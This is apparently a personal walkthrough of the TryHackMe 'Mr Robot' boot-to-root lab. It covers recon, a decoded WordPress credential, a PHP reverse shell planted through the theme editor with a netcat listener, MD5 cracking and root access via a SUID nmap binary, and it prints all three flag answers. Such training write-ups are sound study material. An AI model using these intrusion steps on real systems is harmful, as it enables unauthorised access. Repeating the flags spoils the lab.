# Mr Robot CTF

## Information

- Lab: [Mr Robot CTF](https://tryhackme.com/room/mrrobot)
- Category: Web + Boot2Root
- Difficulty: Medium
- Description:
```text
Can you root this Mr. Robot styled machine? This is a lab machine meant for beginners/intermediate users. There are 3 hidden keys located on the machine, can you find them?
```

## Kill Chain

1. **Reconnaissance:** Scan open ports and find the web server, then enumerate hidden directories.
2. **Initial Access:** Find a base64-encoded credential in `/license`, log in to WordPress as `elliot`, and upload a PHP reverse shell through the theme editor.
3. **Privilege Escalation (user):** Crack the MD5 hash of `robot`'s password and switch to the `robot` user.
4. **Privilege Escalation (root):** Abuse the SUID bit on `/usr/local/bin/nmap` to open an interactive shell as root.

## Solution

First, I scan for open ports on the target IP with `rustscan`:

```sh
rustscan -a <MACHINE_IP> -r 1-65535 -- -sC -sV 
```

```txt
PORT    STATE SERVICE  REASON         VERSION
22/tcp  open  ssh      syn-ack ttl 62 OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 a2:dc:9a:33:30:d3:78:16:6b:9e:cd:b9:cf:de:e8:b9 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDR0AJuGvuYOjLQD09KNQI+HkKx1gMzgQB8zKxJYhAlzRBUNYbJWvWcfUKVSk8JOuBQHr1zIIi0TjZNRRujaWji6OPrOx2/UdusKDC6gF4vZ9wN7E4FE9fECqOzdzQR7AgLkTZctcTBVtRsap5G+LgO6JdegSFxAPVGzK0HuRdksGzhgkXV7J52Nctn3XwwFl1OII/G95tAJPFYD3968n95MF7XqTFgHWaf0vInzb3NEjSkZub6KzNPCcZ5UlrGz5BEL/EwPsEtzAOT57yjapLhokDubwLexyJ+O2ole0CIPRldsu5iF72CwsC4i0bUZfY43tLTLsQSnAyt0mBOEboVwtZzli4X5e+Xd+9x/pUpKbj4LAAZHOTrYJegfFydbf+szm9fDgsFkoLmTUHhUSUYG/THE0DmUZr30pgG+TtGuxMN/8TbQ7CYvR4tsosNlSnBDeBVcWo7AFgX1CC/PQnBiCIE9mnXIOePtme+2KDxpvySLf05WflhwLHVePkm580=
|   256 1e:bf:b5:84:1f:ae:7f:45:88:b3:11:e1:d1:5a:db:7c (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDBYBRQbYoyYUryWZJj+y+ZTYyGFYV6RKJ6Id4E29T/XJbWem3v8qSj6WMenn0j5NU44bNMzH0w3TMtMyj22LiU=
|   256 b2:59:92:2a:a3:de:44:08:09:e1:99:18:a3:47:d0:49 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICIt/K+S88c8mk3DTsgebaSnAPzOwJk/8569pii8uR97
80/tcp  open  http     syn-ack ttl 62 Apache httpd
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-favicon: Unknown favicon MD5: D41D8CD98F00B204E9800998ECF8427E
|_http-server-header: Apache
|_http-title: Site doesn't have a title (text/html).
443/tcp open  ssl/http syn-ack ttl 62 Apache httpd
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html).
|_http-favicon: Unknown favicon MD5: D41D8CD98F00B204E9800998ECF8427E
|_http-server-header: Apache
| ssl-cert: Subject: commonName=www.example.com
| Issuer: commonName=www.example.com
| Public Key type: rsa
| Public Key bits: 1024
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2015-09-16T10:45:03
| Not valid after:  2025-09-13T10:45:03
| MD5:     3c16 3b19 87c3 42ad 6634 c1c9 d0aa fb97
| SHA-1:   ef0c 5fa5 931a 09a5 687c a2c2 80c4 c792 07ce f71b
| SHA-256: 37a8 b3f1 9d82 8a07 e93c a297 70aa 4146 8004 451e c6b9 c779 be0b 44b3 d276 3bd8

...
```

Three ports are open: `22 SSH`, `80 HTTP`, and `443 HTTPS`. I open `http://<MACHINE_IP>` in the browser.

![alt text](images/image.png)

The fake terminal web page looks pretty cool :)

Next, I search for hidden directories with `dirsearch` and keep only responses with status code 200 or 302:

```sh
dirsearch -u http://<IP_MACHINE>/ -i 200,302
```

From the results, I focus on:

```txt
/wp-login/
/readme
/robots.txt
/license
```

The `/wp-login` endpoint shows a WordPress login form.

![alt text](images/image-3.png)

I check `/readme` and get:

```text
I like where you head is at. However I'm not going to help you. 
```

Nothing useful there, so I move on to `/robots.txt`. This is always worth checking in a web CTF. It tells search bots which paths to skip, so it often reveals useful hidden endpoints.

![alt text](images/image-1.png)

There are 2 interesting files: `fsocity.dic` and `key-1-of-3.txt`.

Checking `/fsocity.dic`:

```txt
true
false
wikia
from
the
now
Wikia
extensions
scss
window
http
var
page
Robot
Elliot
styles
and
document
mrrobot
com
ago
function
eps1
null
chat
user
Special
GlobalNavigation
images
net
push
category
Alderson

...
```

It looks like a wordlist, which may be useful in later stages.

Next, I check `/key-1-of-3.txt`.

![alt text](images/image-2.png)

And here is the answer to the first question:

```txt
What is key 1?
```
*Answer: 073403c8a58a1f80d943455fb30724b9*

Last, I check the `/license` endpoint and get:

```txt
what you do just pull code from Rapid9 or some s@#% since when did you become a script kitty?

.
.
.

do you want a password or something?

.
.
.


ZWxsaW90OkVSMjgtMDY1Mgo=
```

The string at the bottom looks like base64, so I run:

```sh
echo "ZWxsaW90OkVSMjgtMDY1Mgo=" | base64 -d
elliot:ER28-0652
```

I get a credential. I try logging into the WordPress form with:

```txt
Username: elliot
Password: ER28-0652
```

It works, and I'm logged into the WordPress dashboard as an admin.

![alt text](images/image-4.png)

With dashboard access, I can get a webshell through the theme's template editor.

On my attacking machine, I start a listener on port `4926`:

```sh
nc -lvnp 4926
```

On the target site, go to `Appearance` -> `Editor` and select a `.php` template. I chose `404.php`:

![alt text](images/image-5.png)

Next, I need a reverse shell payload to replace the entire content of `404.php`. I use the PHP reverse shell from [PentestMonkey](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php).

I change `$ip` to my attacking machine's IP and `$port` to `4926`, paste the script over the entire content of `404.php`, and click `Update File`.

Then I trigger the file by visiting:

```txt
http://<LAB_IP>/wp-content/themes/twentyfifteen/404.php
```

I get a reverse shell as `daemon`.

![alt text](images/image-6.png)

This shell is unstable, so I upgrade it. First, I check whether the web server has Python:

```sh
$ which python3
/usr/bin/python3
```

Python3 is available, so I spawn a stable shell:

```sh
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm

# Ctrl + Z

stty raw -echo;fg
```

After that, I have a stable shell:

![alt text](images/image-7.png)

The second flag is in `/home/robot/key-2-of-3.txt`, but only the `robot` user can read it.

![alt text](images/image-8.png)

I read the `password.raw-md5` file for more clues:

```sh
daemon@ip-...:/home/robot$ cat password.raw-md5 
robot:c3fcd3d76192e4007dfb496cca67e13b
```

This looks like an MD5 hash. I use [CrackStation](https://crackstation.net/) to recover the original value.

And I got it:

![alt text](images/image-9.png)

The string `abcdefghijklmnopqrstuvwxyz` is likely the password for the `robot` user, so I try it:

![alt text](images/image-10.png)

I now have a shell as `robot`.

Like before, this shell is unstable, so I upgrade it the same way I did the `daemon` shell.

Once that's done, I have:

![alt text](images/image-11.png)

The remaining task is to get the second key:

```sh
robot@ip-10-49-143-45:~$ cat key-2-of-3.txt 
822c73956184f694993bede3eb39f959
```

And here is the answer to the question:

```txt
What is key 2?
```
*Answer: 822c73956184f694993bede3eb39f959*

To get the last key, I need root access, because key 3 is in `/root`. I quickly check with:

```sh
sudo -l
ps aux

...
```

Nothing stands out in either output.

Next, I search for SUID files, since those run with the permissions of their owner, which is often root. I use:

```sh
find / -type f -perm -4000 2>/dev/null
```

```txt
robot@ip-...:~$ find / -type f -perm -4000 2>/dev/null
/bin/umount
/bin/mount
/bin/su
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/pkexec
/usr/local/bin/nmap
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/vmware-tools/bin32/vmware-user-suid-wrapper
/usr/lib/vmware-tools/bin64/vmware-user-suid-wrapper
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
```

Among these results, one stands out:

```txt
/usr/local/bin/nmap
```

I check it further:

```sh
robot@ip-...:~$ ls -l /usr/local/bin/nmap
-rwsr-xr-x 1 root root 17272 Jun  2  2025 /usr/local/bin/nmap
```

This is a notable clue because I can run nmap as root. Older versions of nmap had an `interactive` mode that allowed running system commands.

By abusing this, I can run system commands as root.

![alt text](images/image-12.png)

I now have a root shell. The last step is to grab the root key:

```sh
root@ip-...:~# cd /root
root@ip-...:/root# ls 
firstboot_done	key-3-of-3.txt
root@ip-...:/root# cat key-3-of-3.txt 
04787ddef27c3dee1ee161b21670b4e4
```

So here is the answer to the final question:

```txt
What is key 3?
```

*Answer: 04787ddef27c3dee1ee161b21670b4e4*

The lab is solved!